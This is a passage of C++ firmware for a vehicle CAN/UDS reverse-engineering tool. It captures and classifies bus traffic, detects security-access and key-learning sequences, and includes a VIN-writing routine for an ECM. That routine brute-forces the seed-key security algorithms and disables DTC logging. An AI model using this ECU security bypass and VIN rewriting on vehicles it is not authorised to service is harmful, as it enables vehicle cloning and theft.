void SuzukiReverseEngineering::calculateIDStatistics() {
    idStatsCount_ = 0;
    for (uint16_t i = 0; i < captureCount_ && idStatsCount_ < MAX_UNIQUE_IDS; i++) {
        RevEngFrame& f = capturedFrames_[i];
        bool found = false;
        for (uint8_t s = 0; s < idStatsCount_; s++) {
            if (idStats_[s].can_id == f.id && idStats_[s].is_swcan == f.is_swcan) {
                idStats_[s].frame_count++;
                idStats_[s].last_seen_ms = f.timestamp_ms;
                // Track changing bytes
                if (idStats_[s].frame_count == 2) {
                    // Compare with first occurrence data to find changing bytes
                    for (uint16_t j = 0; j < i; j++) {
                        if (capturedFrames_[j].id == f.id && capturedFrames_[j].is_swcan == f.is_swcan) {
                            for (uint8_t b = 0; b < f.dlc; b++) {
                                if (capturedFrames_[j].data[b] != f.data[b])
                                    idStats_[s].changing_bytes_mask |= (1 << b);
                            }
                            break;
                        }
                    }
                }
                idStats_[s].avg_entropy = (idStats_[s].avg_entropy * (idStats_[s].frame_count - 1) + f.entropy) / idStats_[s].frame_count;
                found = true;
                break;
            }
        }
        if (!found) {
            IDStatistics& st = idStats_[idStatsCount_++];
            memset(&st, 0, sizeof(IDStatistics));
            st.can_id = f.id;
            st.frame_count = 1;
            st.first_seen_ms = f.timestamp_ms;
            st.last_seen_ms = f.timestamp_ms;
            st.is_swcan = f.is_swcan;
            st.primary_category = f.category;
            st.avg_entropy = f.entropy;
            // CAN Matrix lookup
            for (uint8_t m = 0; m < CAN_MATRIX_COUNT; m++) {
                if (CAN_MATRIX[m].can_id == f.id && CAN_MATRIX[m].is_swcan == f.is_swcan) {
                    st.signal_name = CAN_MATRIX[m].name;
                    st.is_periodic = true;
                    st.period_ms = CAN_MATRIX[m].cycle_ms;
                    break;
                }
            }
        }
    }
    // Calculate periods for unknown periodic signals
    for (uint8_t s = 0; s < idStatsCount_; s++) {
        if (idStats_[s].frame_count >= 3 && !idStats_[s].is_periodic) {
            uint32_t totalInterval = idStats_[s].last_seen_ms - idStats_[s].first_seen_ms;
            if (idStats_[s].frame_count > 1) {
                idStats_[s].period_ms = totalInterval / (idStats_[s].frame_count - 1);
                if (idStats_[s].period_ms > 0 && idStats_[s].period_ms < 5000) {
                    idStats_[s].is_periodic = true;
                }
            }
        }
    }
}

uint8_t SuzukiReverseEngineering::detectRequestResponsePairs() {
    correlationCount_ = 0;
    for (uint16_t i = 0; i < captureCount_ && correlationCount_ < MAX_CORRELATIONS; i++) {
        RevEngFrame& req = capturedFrames_[i];
        if (!req.is_uds || req.is_positive_response || req.category == CAT_UDS_NEGATIVE_RESPONSE) continue;
        
        uint16_t resp_idx;
        if (correlateRequestResponse(i, resp_idx)) {
            RequestResponsePair& pair = correlations_[correlationCount_++];
            pair.request_idx = i;
            pair.response_idx = resp_idx;
            pair.response_time_ms = capturedFrames_[resp_idx].timestamp_ms - req.timestamp_ms;
            pair.service = req.uds_service;
            pair.is_positive = capturedFrames_[resp_idx].is_positive_response;
            pair.nrc = capturedFrames_[resp_idx].nrc_code;
            pair.confidence = 0.95f;
            req.correlated_idx = resp_idx;
            req.response_time_ms = pair.response_time_ms;
        }
    }
    return correlationCount_;
}

bool SuzukiReverseEngineering::correlateRequestResponse(uint16_t req_idx, uint16_t& resp_idx) {
    RevEngFrame& req = capturedFrames_[req_idx];
    uint32_t expected_rx = req.id + 8; // Standard: 0x7E0→0x7E8
    if (req.id >= 0x241 && req.id <= 0x24F) expected_rx = req.id + 0x400; // GM: 0x241→0x641
    
    for (uint16_t j = req_idx + 1; j < captureCount_ && j < req_idx + 50; j++) {
        RevEngFrame& resp = capturedFrames_[j];
        if (resp.id != expected_rx) continue;
        if (resp.is_swcan != req.is_swcan) continue;
        if (resp.timestamp_ms - req.timestamp_ms > 3000) break;
        
        // Positive response: SID + 0x40
        if (resp.data[0] == (req.uds_service | 0x40)) {
            resp_idx = j;
            return true;
        }
        // Negative response for our service
        if (resp.data[0] == 0x7F && resp.dlc >= 2 && resp.data[1] == req.uds_service) {
            resp_idx = j;
            return true;
        }
    }
    return false;
}

uint8_t SuzukiReverseEngineering::detectPeriodicFrames() {
    uint8_t count = 0;
    for (uint8_t s = 0; s < idStatsCount_; s++) {
        if (idStats_[s].is_periodic && patternCount_ < MAX_PATTERNS_DETECTED) {
            DetectedPattern& p = detectedPatterns_[patternCount_];
            memset(&p, 0, sizeof(DetectedPattern));
            p.pattern_id = patternCount_;
            snprintf(p.name, sizeof(p.name), "Periodic 0x%03X (%ums)",
                     idStats_[s].can_id, idStats_[s].period_ms);
            p.primary_category = CAT_PERIODIC_HEARTBEAT;
            p.is_periodic = true;
            p.avg_interval_ms = idStats_[s].period_ms;
            p.occurrence_count = idStats_[s].frame_count;
            p.confidence = 0.9f;
            if (idStats_[s].signal_name) {
                snprintf(p.description, sizeof(p.description), "CAN Matrix: %s, Period %ums, %u frames",
                         idStats_[s].signal_name, idStats_[s].period_ms, idStats_[s].frame_count);
            } else {
                snprintf(p.description, sizeof(p.description), "Unknown periodic signal, Period %ums, %u frames",
                         idStats_[s].period_ms, idStats_[s].frame_count);
            }
            patternCount_++;
            count++;
        }
    }
    return count;
}

uint8_t SuzukiReverseEngineering::detectPatterns(float min_confidence) {
    // Detect UDS conversation patterns
    for (uint16_t i = 0; i + 1 < correlationCount_ && patternCount_ < MAX_PATTERNS_DETECTED; i++) {
        RequestResponsePair& p1 = correlations_[i];
        RequestResponsePair& p2 = correlations_[i + 1];
        if (p1.service == 0x27 && p2.service == 0x27) {
            // Security access pattern
            DetectedPattern& pat = detectedPatterns_[patternCount_];
            memset(&pat, 0, sizeof(DetectedPattern));
            pat.pattern_id = patternCount_;
            snprintf(pat.name, sizeof(pat.name), "Security Access Sequence");
            pat.primary_category = CAT_SECURITY_SEED;
            pat.is_request_response = true;
            pat.requires_security = true;
            pat.frame_indices[0] = p1.request_idx;
            pat.frame_indices[1] = p1.response_idx;
            pat.frame_indices[2] = p2.request_idx;
            pat.frame_indices[3] = p2.response_idx;
            pat.frame_count = 4;
            pat.confidence = 0.95f;
            snprintf(pat.description, sizeof(pat.description),
                     "Seed-Key exchange: Req→Seed→Key→Unlock. Response time: %ums/%ums",
                     p1.response_time_ms, p2.response_time_ms);
            patternCount_++;
        }
        if (p1.service == 0x10 && p2.service == 0x27) {
            // Session + Security pattern
            DetectedPattern& pat = detectedPatterns_[patternCount_];
            memset(&pat, 0, sizeof(DetectedPattern));
            pat.pattern_id = patternCount_;
            snprintf(pat.name, sizeof(pat.name), "Session→Security Unlock");
            pat.primary_category = CAT_SESSION_CONTROL;
            pat.is_request_response = true;
            pat.requires_security = true;
            pat.changes_state = true;
            pat.confidence = 0.92f;
            snprintf(pat.description, sizeof(pat.description),
                     "Extended session followed by security unlock sequence");
            patternCount_++;
        }
    }
    // Detect TDM key learning pattern
    for (uint16_t i = 0; i + 3 < captureCount_ && patternCount_ < MAX_PATTERNS_DETECTED; i++) {
        if (detectKeyLearningPattern(i)) break; // Only detect once
    }
    return patternCount_;
}

bool SuzukiReverseEngineering::detectTDMPattern(const RevEngFrame& frame) {
    return (frame.id == 0x621 || frame.id == 0x641 || frame.id == 0x629 || frame.id == 0x649);
}

bool SuzukiReverseEngineering::detectKeyLearningPattern(uint16_t start_idx) {
    // Look for TDM 0x621 → 0x641 → session → security sequence
    uint8_t tdm621_count = 0, tdm641_count = 0;
    for (uint16_t i = start_idx; i < captureCount_ && i < start_idx + 200; i++) {
        if (capturedFrames_[i].id == 0x621) tdm621_count++;
        if (capturedFrames_[i].id == 0x641) tdm641_count++;
    }
    if (tdm621_count >= 3 && tdm641_count >= 3 && patternCount_ < MAX_PATTERNS_DETECTED) {
        DetectedPattern& pat = detectedPatterns_[patternCount_];
        memset(&pat, 0, sizeof(DetectedPattern));
        pat.pattern_id = patternCount_;
        snprintf(pat.name, sizeof(pat.name), "TDM Key Learning Pattern");
        pat.primary_category = CAT_TDM_KEYFOB;
        pat.requires_security = true;
        pat.changes_state = true;
        pat.confidence = 0.85f;
        snprintf(pat.description, sizeof(pat.description),
                 "TDM Key Learning: %u TDM621 + %u TDM641 frames detected",
                 tdm621_count, tdm641_count);
        patternCount_++;
        return true;
    }
    return false;
}

uint8_t SuzukiReverseEngineering::learnSequencesFromCapture() {
    if (correlationCount_ == 0) return 0;
    uint8_t learned = 0;
    
    // Learn from UDS conversation pairs
    for (uint16_t i = 0; i < correlationCount_ && learnedSeqCount_ < MAX_SEQUENCES_LEARNED; i++) {
        RequestResponsePair& pair = correlations_[i];
        if (!pair.is_positive) continue;
        
        RevEngFrame& req = capturedFrames_[pair.request_idx];
        LearnedSequence& seq = learnedSequences_[learnedSeqCount_];
        memset(&seq, 0, sizeof(LearnedSequence));
        
        snprintf(seq.name, sizeof(seq.name), "UDS_%s_0x%03X",
                 serviceToString(pair.service), req.id);
        snprintf(seq.description, sizeof(seq.description),
                 "Learned from capture: %s to 0x%03X, resp %ums",
                 serviceToString(pair.service), req.id, pair.response_time_ms);
        
        seq.steps[0].id = req.id;
        memcpy(seq.steps[0].data, req.data, req.dlc);
        seq.steps[0].dlc = req.dlc;
        seq.steps[0].delay_after_ms = pair.response_time_ms + 100;
        seq.steps[0].use_canhs = !req.is_swcan;
        seq.steps[0].wait_response = true;
        seq.steps[0].expected_response_id = req.id + 8;
        seq.step_count = 1;
        
        if (pair.service == 0x27) seq.requires_security_unlock = true;
        if (pair.service == 0x10) seq.requires_extended_session = true;
        
        seq.learned_at_ms = millis();
        learnedSeqCount_++;
        learned++;
    }
    Serial.printf("[REVENG] Learned %u sequences from %u correlations\n", learned, correlationCount_);
    return learned;
}

bool SuzukiReverseEngineering::generateFunctionFromPattern(uint16_t pattern_id, const char* name) {
    if (pattern_id >= patternCount_) return false;
    // Patterns are stored; sequence generation happens in learnSequencesFromCapture
    return true;
}

float SuzukiReverseEngineering::calculateFrameSimilarity(const RevEngFrame& f1, const RevEngFrame& f2) {
    if (f1.id != f2.id || f1.dlc != f2.dlc) return 0.0f;
    uint8_t matching = 0;
    for (uint8_t i = 0; i < f1.dlc; i++) {
        if (f1.data[i] == f2.data[i]) matching++;
    }
    return (float)matching / f1.dlc;
}

// ═══════════════════════════════════════════════════════════════════════
//  OPERACIONES UDS REALES (via UDSClient ISO-TP)
// ═══════════════════════════════════════════════════════════════════════

UDSClient* SuzukiReverseEngineering::selectUDS(bool use_canhs) {
    return use_canhs ? hsUds_ : swUds_;
}

void SuzukiReverseEngineering::configureUDS(UDSClient* uds, uint32_t tx, uint32_t rx, uint32_t timeout) {
    if (!uds) return;
    uds->setTxRxIDs(tx, rx);
    uds->setTimeout(timeout);
}

bool SuzukiReverseEngineering::sendUDSRequest(uint32_t tx_id, uint32_t rx_id,
    const uint8_t* request, uint8_t req_len,
    uint8_t* response, uint8_t& resp_len, bool use_canhs)
{
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) { lastError_ = "UDS client not available"; return false; }
    
    configureUDS(uds, tx_id, rx_id, 3000);
    
    uint16_t rLen = UDS_RX_BUF;
    bool ok = uds->rawSendReceive(request, req_len, response, &rLen);
    resp_len = (rLen > 255) ? 255 : (uint8_t)rLen;
    
    if (!ok) {
        lastError_ = "ISO-TP send/receive failed";
        return false;
    }
    
    // Check for negative response
    if (rLen >= 3 && response[0] == 0x7F) {
        lastError_ = String("NRC 0x") + String(response[2], HEX);
    } else {
        lastError_ = "";
    }
    return true;
}

bool SuzukiReverseEngineering::readDID(uint16_t did, DIDResult& result, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) { lastError_ = "UDS N/A"; return false; }
    
    result.did = did;
    result.success = false;
    result.read_time_ms = millis();
    
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    uint8_t data[255];
    uint8_t len = 0;
    uint32_t start = millis();
    
    if (uds->readDataByIdentifier(did, data, &len)) {
        result.success = true;
        result.length = len;
        memcpy(result.data, data, len);
        result.read_time_ms = millis() - start;
        result.confidence = 1.0f;
        
        // Auto-decode known DIDs
        const char* name = didToString(did);
        snprintf(result.description, sizeof(result.description), "%s", name);
        return true;
    }
    
    result.nrc = uds->getLastNRC();
    result.read_time_ms = millis() - start;
    lastError_ = String("ReadDID 0x") + String(did, HEX) + " NRC: " + String(result.nrc, HEX);
    return true; // Return true = communication happened; check result.success
}

bool SuzukiReverseEngineering::readDIDFromModule(uint8_t module_idx, uint16_t did, DIDResult& result) {
    if (module_idx >= discoveredModuleCount_) return false;
    DiscoveredModule& mod = discoveredModules_[module_idx];
    
    UDSClient* uds = selectUDS(!mod.is_swcan);
    if (!uds) return false;
    
    configureUDS(uds, mod.tx_id, mod.rx_id);
    
    result.did = did;
    result.success = false;
    uint8_t data[255], len = 0;
    uint32_t start = millis();
    
    if (uds->readDataByIdentifier(did, data, &len)) {
        result.success = true;
        result.length = len;
        memcpy(result.data, data, len);
        result.confidence = 1.0f;
    } else {
        result.nrc = uds->getLastNRC();
    }
    result.read_time_ms = millis() - start;
    snprintf(result.description, sizeof(result.description), "%s→%s", mod.name, didToString(did));
    return true;
}

bool SuzukiReverseEngineering::readVIN(char vin[18]) {
    DIDResult r;
    if (readDID(0xF190, r, true) && r.success && r.length >= 17) {
        memcpy(vin, r.data, 17);
        vin[17] = '\0';
        return true;
    }
    // Try SWCAN
    if (readDID(0xF190, r, false) && r.success && r.length >= 17) {
        memcpy(vin, r.data, 17);
        vin[17] = '\0';
        return true;
    }
    return false;
}

bool SuzukiReverseEngineering::readECUSoftwareVersion(char version[32]) {
    DIDResult r;
    if (readDID(0xF195, r, true) && r.success) {
        uint8_t len = r.length > 31 ? 31 : r.length;
        memcpy(version, r.data, len);
        version[len] = '\0';
        return true;
    }
    return false;
}

bool SuzukiReverseEngineering::writeDID(uint16_t did, const uint8_t* data, uint8_t length, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    Serial.printf("[REVENG] WriteDID 0x%04X (%u bytes) on %s\n", did, length, use_canhs ? "CANHS" : "SWCAN");
    
    bool ok = uds->writeDataByIdentifier(did, data, length);
    if (!ok) {
        lastError_ = String("WriteDID 0x") + String(did, HEX) + " NRC: 0x" + String(uds->getLastNRC(), HEX);
        Serial.printf("[REVENG] WriteDID FAILED: NRC 0x%02X\n", uds->getLastNRC());
    } else {
        Serial.printf("[REVENG] WriteDID 0x%04X OK\n", did);
    }
    return ok;
}

bool SuzukiReverseEngineering::writeDIDToModule(uint8_t module_idx, uint16_t did, const uint8_t* data, uint8_t length) {
    if (module_idx >= discoveredModuleCount_) return false;
    DiscoveredModule& mod = discoveredModules_[module_idx];
    UDSClient* uds = selectUDS(!mod.is_swcan);
    if (!uds) return false;
    configureUDS(uds, mod.tx_id, mod.rx_id);
    
    Serial.printf("[REVENG] WriteDID 0x%04X to %s (%u bytes)\n", did, mod.name, length);
    
    bool ok = uds->writeDataByIdentifier(did, data, length);
    if (!ok) {
        lastError_ = String("WriteDID ") + mod.name + " NRC: 0x" + String(uds->getLastNRC(), HEX);
        Serial.printf("[REVENG] WriteDID to %s FAILED: NRC 0x%02X\n", mod.name, uds->getLastNRC());
    }
    return ok;
}

bool SuzukiReverseEngineering::writeVIN(const char* vin) {
    if (strlen(vin) != 17) return false;
    return writeDID(0xF190, (const uint8_t*)vin, 17, true);
}

// ═══════════════════════════════════════════════════════════════════════
//  FULL VIN PROGRAMMING — ECM (CANHS UDS) + BCM (SWCAN GMLAN)
//  Procedimientos completos con manejo de sesión y seguridad
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::writeVINToECM(const char* vin) {
    if (!vin || strlen(vin) != 17) {
        lastError_ = "VIN must be exactly 17 characters";
        return false;
    }
    if (!hsUds_) { lastError_ = "CANHS UDS not available"; return false; }

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.println("║  WRITE VIN TO ECM — CANHS UDS ISO 14229 (v2 TIMING) ║");
    Serial.printf( "║  VIN: %.17s                          ║\n", vin);
    Serial.println("║  Target: 0x7E0 → 0x7E8 (ECM)                       ║");
    Serial.println("║  P2*=5000ms | TesterPresent keepalive entre pasos   ║");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    // ── GM timing constants ──
    const uint32_t P2_STAR     = 5000;  // P2* extended timing (GM programming mode)
    const uint32_t P2_NORMAL   = 3000;  // P2 normal timing
    const uint32_t SEC_LOCKOUT = 11000; // Security lockout wait (NRC 0x36/0x37)
    const uint32_t FLASH_WAIT  = 500;   // Post-flash-write stabilization
    const uint32_t STEP_GAP    = 100;   // Gap between diagnostic steps

    configureUDS(hsUds_, 0x7E0, 0x7E8, P2_STAR);

    // ── Helper: wait with watchdog + testerPresent keepalive ──
    auto safeWait = [&](uint32_t ms, const char* reason) {
        Serial.printf("[VIN-ECM] ⏳ %s (%lums)...\n", reason, ms);
        uint32_t elapsed = 0;
        while (elapsed < ms) {
            uint32_t chunk = (ms - elapsed > 1000) ? 1000 : (ms - elapsed);
            delay(chunk);
            elapsed += chunk;
            feedWatchdog();
            // Send TesterPresent every 2s to keep session alive
            if (elapsed % 2000 < chunk) {
                hsUds_->testerPresent(true);
            }
        }
    };

    // ── Helper: session control with NRC retry + P2* timing ──
    auto sessionWithRetry = [&](uint8_t session, const char* name, int maxRetries = 4) -> bool {
        for (int attempt = 1; attempt <= maxRetries; attempt++) {
            if (hsUds_->diagnosticSessionControl(session)) {
                Serial.printf("[VIN-ECM] ✓ %s OK (attempt %d)\n", name, attempt);
                return true;
            }
            uint8_t nrc = hsUds_->getLastNRC();
            Serial.printf("[VIN-ECM] %s NRC 0x%02X (%s) attempt %d/%d\n",
                          name, nrc, UDSClient::nrcToString(nrc), attempt, maxRetries);

            if (nrc == 0x37) {
                safeWait(SEC_LOCKOUT, "NRC 0x37 requiredTimeDelayNotExpired");
            } else if (nrc == 0x78) {
                safeWait(P2_STAR, "NRC 0x78 ResponsePending (P2*)");
            } else if (nrc == 0x22) {
                Serial.println("[VIN-ECM] ⚠ NRC 0x22 conditionsNotCorrect — reset to Default first");
                hsUds_->diagnosticSessionControl(0x01);
                safeWait(500, "Post-reset stabilization");
            } else if (nrc == 0x7F) {
                // serviceNotSupportedInActiveSession — try going through default
                hsUds_->diagnosticSessionControl(0x01);
                safeWait(300, "Return to default before retry");
            } else {
                break;
            }
        }
        return false;
    };

    // ── Helper: WriteDID with P2* and NRC 0x78 loop (GM flash write can take seconds) ──
    auto writeDIDWithP2Star = [&](uint16_t did, const uint8_t* data, uint8_t len, int maxRetries = 4) -> bool {
        for (int attempt = 1; attempt <= maxRetries; attempt++) {
            bool ok = hsUds_->writeDataByIdentifier(did, data, len);
            if (ok) return true;

            uint8_t nrc = hsUds_->getLastNRC();
            Serial.printf("[VIN-ECM] WriteDID 0x%04X attempt %d NRC 0x%02X (%s)\n",
                          did, attempt, nrc, UDSClient::nrcToString(nrc));

            if (nrc == 0x78) {
                // ResponsePending — ECU is processing, wait P2* and check again
                safeWait(P2_STAR, "NRC 0x78 ResponsePending — ECU escribiendo flash");
            } else if (nrc == 0x37) {
                safeWait(SEC_LOCKOUT, "NRC 0x37 requiredTimeDelay");
            } else if (nrc == 0x72) {
                // generalProgrammingFailure — re-try after delay
                safeWait(1000, "NRC 0x72 generalProgrammingFailure");
            } else if (nrc == 0x33) {
                // securityAccessDenied — try re-unlocking
                Serial.println("[VIN-ECM] ⚠ NRC 0x33 securityAccessDenied — session may have timed out");
                safeWait(300, "Pre-retry delay");
            } else if (nrc == 0x22) {
                // conditionsNotCorrect — maybe need programming session
                Serial.println("[VIN-ECM] ⚠ NRC 0x22 — trying to re-enter ProgSession");
                hsUds_->diagnosticSessionControl(0x02);
                safeWait(200, "Post-session switch");
            } else if (nrc == 0x31) {
                // requestOutOfRange — try alternate DID
                Serial.printf("[VIN-ECM] ⚠ NRC 0x31 requestOutOfRange for DID 0x%04X\n", did);
                break;
            } else {
                break;
            }
        }
        return false;
    };

    // ═══════════════════════════════════════════════════════════════
    //  STEP 0: Reset to Default Session (clean leftover state)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 0/8: Reset to Default Session (0x10 0x01)...");
    hsUds_->diagnosticSessionControl(0x01);
    safeWait(300, "Post-reset stabilization");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 1: Read current VIN (diagnose corruption)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 1/8: Read current VIN (diagnose state)...");
    {
        uint8_t curVin[32]; uint8_t cvLen = sizeof(curVin);
        if (hsUds_->readDataByIdentifier(0xF190, curVin, &cvLen) && cvLen >= 17) {
            char vinStr[18]; memcpy(vinStr, curVin, 17); vinStr[17] = '\0';
            Serial.printf("[VIN-ECM] Current VIN: %s\n", vinStr);
            // Check if VIN is corrupt (all 0x00, all 0xFF, or non-printable)
            bool corrupt = true;
            for (int i = 0; i < 17; i++) {
                if (curVin[i] >= 0x30 && curVin[i] <= 0x5A) { corrupt = false; break; }
            }
            if (corrupt) {
                Serial.println("[VIN-ECM] ⚠⚠⚠ VIN CORRUPTO DETECTADO — modo recuperación activado");
                Serial.printf("[VIN-ECM] Raw: ");
                for (int i = 0; i < cvLen; i++) Serial.printf("%02X ", curVin[i]);
                Serial.println();
            } else if (memcmp(curVin, vin, 17) == 0) {
                Serial.println("[VIN-ECM] ✓ VIN ya coincide — no es necesario escribir");
                return true;
            }
        } else {
            Serial.printf("[VIN-ECM] ⚠ No se pudo leer VIN actual (NRC 0x%02X) — ECU posiblemente en blanco/corrupto\n",
                          hsUds_->getLastNRC());
        }
    }
    safeWait(STEP_GAP, "Inter-step gap");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 2: Extended Diagnostic Session (0x03)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 2/8: Extended Session (0x10 0x03)...");
    if (!sessionWithRetry(0x03, "ExtSession", 4)) {
        lastError_ = String("ECM ExtSession NRC: 0x") + String(hsUds_->getLastNRC(), HEX) +
                     " (" + UDSClient::nrcToString(hsUds_->getLastNRC()) + ")";
        Serial.printf("[VIN-ECM] ❌ ExtSession FAILED: NRC 0x%02X\n", hsUds_->getLastNRC());
        return false;
    }
    safeWait(STEP_GAP, "Post-ExtSession");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 3: Disable DTC Setting (0x85 0x02) — best effort
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 3/8: Disable DTC Setting (0x85 0x02)...");
    hsUds_->controlDTCSetting(false);
    hsUds_->testerPresent(true); // keepalive
    safeWait(STEP_GAP, "Post-DisableDTC");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 4: Programming Session (0x02) — required for VIN write on GM
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 4/8: Programming Session (0x10 0x02)...");
    bool progSession = sessionWithRetry(0x02, "ProgSession", 3);
    if (!progSession) {
        Serial.println("[VIN-ECM] ⚠ ProgSession failed — continuing in ExtSession");
        sessionWithRetry(0x03, "ExtSession-Recover", 2);
        safeWait(STEP_GAP, "Post-ExtSession recover");
    }
    hsUds_->testerPresent(true); // keepalive
    safeWait(200, "Post-ProgSession stabilization");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 5: Security Access (adaptive — multi-level + bruteforce)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 5/8: Security Access (0x27)...");
    bool secUnlocked = false;
    uint8_t seed[32]; uint8_t seedLen = 0;

    // ── Try known algorithm first (fastest path) ──
    auto trySeedKey = [&](uint8_t level) -> bool {
        if (!hsUds_->requestSeed(level, seed, &seedLen)) {
            uint8_t nrc = hsUds_->getLastNRC();
            if (nrc == 0x37) {
                safeWait(SEC_LOCKOUT, "NRC 0x37 Security lockout");
                return hsUds_->requestSeed(level, seed, &seedLen) && seedLen == 0;
            }
            return false;
        }
        if (seedLen == 0) {
            Serial.printf("[VIN-ECM] ✓ Already unlocked at level 0x%02X (zero seed)\n", level);
            return true;
        }
        uint32_t seedVal = 0;
        for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
        Serial.printf("[VIN-ECM] Seed level 0x%02X: 0x%08X (%u bytes)\n", level, seedVal, seedLen);

        // Try known algo first
        if (securityState_.algorithm_known) {
            uint32_t key = calculateSeedToKey(seedVal, level, securityState_.working_algo);
            uint8_t kb[4] = { (uint8_t)(key>>24), (uint8_t)(key>>16), (uint8_t)(key>>8), (uint8_t)key };
            uint8_t kl = (seedLen <= 2) ? 2 : 4;
            if (hsUds_->sendKey(level, (kl == 2) ? &kb[2] : kb, kl)) {
                Serial.printf("[VIN-ECM] ✓ Unlocked with known algo %s\n", algoToString(securityState_.working_algo));
                return true;
            }
            feedWatchdog(); delay(250);
        }

        // Bruteforce all algorithms
        for (uint8_t algo = 0; algo < ALGO_COUNT; algo++) {
            // Re-request seed (may have changed after failed attempt)
            if (!hsUds_->requestSeed(level, seed, &seedLen)) break;
            if (seedLen == 0) return true;
            seedVal = 0;
            for (uint8_t j = 0; j < seedLen && j < 4; j++) seedVal = (seedVal << 8) | seed[j];

            uint32_t key = calculateSeedToKey(seedVal, level, (SecurityAlgo)algo);
            uint8_t kb[4] = { (uint8_t)(key>>24), (uint8_t)(key>>16), (uint8_t)(key>>8), (uint8_t)key };
            uint8_t kl = (seedLen <= 2) ? 2 : 4;

            if (hsUds_->sendKey(level, (kl == 2) ? &kb[2] : kb, kl)) {
                Serial.printf("[VIN-ECM] ✓ UNLOCKED level 0x%02X algo %s\n", level, algoToString((SecurityAlgo)algo));
                securityState_.working_algo = (SecurityAlgo)algo;
                securityState_.algorithm_known = true;
                return true;
            }
            uint8_t nrc = hsUds_->getLastNRC();
            feedWatchdog();
            if (nrc == 0x36 || nrc == 0x37) {
                safeWait(SEC_LOCKOUT, "Security lockout (NRC 0x36/0x37)");
            } else {
                delay(200);
            }
        }
        return false;
    };

    // Try standard security levels used by GM
    const uint8_t secLevels[] = { 0x01, 0x03, 0x11, 0x61 };
    for (uint8_t li = 0; li < 4 && !secUnlocked; li++) {
        Serial.printf("[VIN-ECM] Trying security level 0x%02X...\n", secLevels[li]);
        secUnlocked = trySeedKey(secLevels[li]);
        if (!secUnlocked) {
            feedWatchdog();
            delay(300);
        }
    }

    if (!secUnlocked) {
        Serial.println("[VIN-ECM] ⚠ Security NOT unlocked — attempting WriteDID anyway (some ECUs allow it)");
    }
    hsUds_->testerPresent(true); // keepalive after security
    safeWait(200, "Post-security stabilization");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 6: Write VIN — multi-DID strategy for corrupt ECU
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 6/8: WriteDID VIN (multi-DID strategy)...");
    hsUds_->testerPresent(true); // keepalive right before write

    bool writeOk = false;
    // Primary: UDS DID 0xF190 (ISO 14229 standard VIN)
    Serial.println("[VIN-ECM]   → Trying DID 0xF190 (UDS standard)...");
    writeOk = writeDIDWithP2Star(0xF190, (const uint8_t*)vin, 17, 4);

    // Fallback 1: DID 0x0901 (Mode 9 PID 02 — some GM ECMs)
    if (!writeOk) {
        Serial.println("[VIN-ECM]   → Trying DID 0x0902 (Mode9/PID02 fallback)...");
        writeOk = writeDIDWithP2Star(0x0902, (const uint8_t*)vin, 17, 2);
    }

    // Fallback 2: Try in ExtSession if ProgSession was active
    if (!writeOk && progSession) {
        Serial.println("[VIN-ECM]   → Fallback: switching to ExtSession for write...");
        hsUds_->diagnosticSessionControl(0x03);
        safeWait(200, "Post-session switch");
        hsUds_->testerPresent(true);
        writeOk = writeDIDWithP2Star(0xF190, (const uint8_t*)vin, 17, 3);
    }

    if (!writeOk) {
        lastError_ = String("ECM WriteDID VIN NRC: 0x") + String(hsUds_->getLastNRC(), HEX) +
                     " (" + UDSClient::nrcToString(hsUds_->getLastNRC()) + ")";
        Serial.printf("[VIN-ECM] ❌ WriteDID FAILED: NRC 0x%02X (%s)\n",
                      hsUds_->getLastNRC(), UDSClient::nrcToString(hsUds_->getLastNRC()));
        hsUds_->diagnosticSessionControl(0x01);
        hsUds_->controlDTCSetting(true);
        return false;
    }
    Serial.println("[VIN-ECM] ✓ WriteDID OK — VIN written to ECM!");
    safeWait(FLASH_WAIT, "Post-flash write stabilization");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 7: Verify VIN readback
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 7/8: Verify ReadDID 0xF190...");
    hsUds_->testerPresent(true);
    uint8_t readBuf[32]; uint8_t readLen = sizeof(readBuf);
    bool verifyOk = false;

    // Some ECMs need to return to ExtSession before read works
    for (int vAttempt = 0; vAttempt < 2 && !verifyOk; vAttempt++) {
        if (vAttempt == 1) {
            hsUds_->diagnosticSessionControl(0x03); // Try ExtSession
            safeWait(200, "Switched to ExtSession for verify");
        }
        readLen = sizeof(readBuf);
        if (hsUds_->readDataByIdentifier(0xF190, readBuf, &readLen)) {
            if (readLen >= 17 && memcmp(readBuf, vin, 17) == 0) {
                Serial.println("[VIN-ECM] ✓ VIN VERIFIED — readback matches!");
                verifyOk = true;
            } else {
                Serial.printf("[VIN-ECM] ⚠ VIN readback mismatch! Got %u bytes: ", readLen);
                for (uint16_t i = 0; i < readLen && i < 20; i++) Serial.printf("%02X ", readBuf[i]);
                Serial.println();
            }
        } else {
            Serial.printf("[VIN-ECM] ⚠ Verify read attempt %d NRC 0x%02X\n", vAttempt + 1, hsUds_->getLastNRC());
        }
    }

    // ═══════════════════════════════════════════════════════════════
    //  STEP 8: Cleanup — DefaultSession + EnableDTCs + ECUReset
